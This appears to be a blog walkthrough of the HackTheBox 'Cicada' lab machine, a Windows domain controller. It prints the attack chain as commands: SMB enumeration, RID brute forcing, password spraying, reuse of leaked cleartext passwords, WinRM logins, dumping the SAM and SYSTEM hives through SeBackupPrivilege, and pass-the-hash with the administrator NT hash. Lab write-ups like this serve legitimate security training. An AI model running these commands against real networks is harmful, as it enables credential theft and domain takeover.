---
title: "Hackthebox Cicada Walkthrough"
description: "Hackthebox Cicada Walkthrough"
date: 2026-11-22 11:58:10 +0530
categories: [Walkthrough]
tags: [hackthebox,Cicada,Walkthrough,Windows]
image :
    path : /assets/img/cicada/banner.png
---

- Cicada is a Windows Easy Level Machine . a guest-readable share leaks a default onboarding password , i spray it to find a valid user , chain a cleartext password left in a user's description and in a share script to reach emily.oscars , and finally abuse SeBackupPrivilege to dump the SAM and SYSTEM hives for the administrator hash .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows a DC for `cicada.htb` . the guest account can read the `HR` share , which holds a welcome note with the default password .

```
$ smbmap -H 10.129.13.48 -u guest -r HR
    Notice from HR.txt
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

- a RID brute over the guest session gives me the domain user list .

```
$ nxc smb 10.129.13.48 -u 'asss' -p '' --rid-brute
    john.smoulder  sarah.dantelia  michael.wrightson  david.orelious  emily.oscars
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- spraying the default password finds `michael.wrightson` . with his creds i enumerate the users and spot a password David left in his own account description .

```
$ crackmapexec smb cicada.htb -u michael.wrightson -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
cicada.htb\david.orelious  desc: Just in case I forget my password is aRt$Lp#7t*VQ!3
```

- david can read the `DEV` share , which has a backup script holding emily.oscars' password . emily can log in over WinRM and holds user.txt .

```
emily.oscars:Q!3@Lp#M6b*7t*Vt
$ evil-winrm -i 10.129.13.48 -u 'emily.oscars' -p 'Q!3@Lp#M6b*7t*Vt'
*Evil-WinRM* PS C:\Users\emily.oscars.CICADA\Desktop> type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- emily holds `SeBackupPrivilege` , which lets me read any file on disk . i use it to back up the SAM and SYSTEM registry hives .

```
*Evil-WinRM* PS C:\Temp> reg save hklm\sam c:\Temp\sam
*Evil-WinRM* PS C:\Temp> reg save hklm\system c:\Temp\system
```

- i pull both hives down and extract the administrator NT hash with pypykatz , then pass it over WinRM to read root.txt .

```
$ pypykatz registry --sam sam system
Administrator:500:...:2b87e7c93a3e8a0ea4a581937016f341:::
$ evil-winrm -i 10.129.13.48 -u Administrator -H 2b87e7c93a3e8a0ea4a581937016f341
*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
```

- Cicada done . a default password in a guest share , a chain of cleartext passwords left in a description and a share script to reach emily , and SeBackupPrivilege abused to dump the SAM for the administrator hash .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
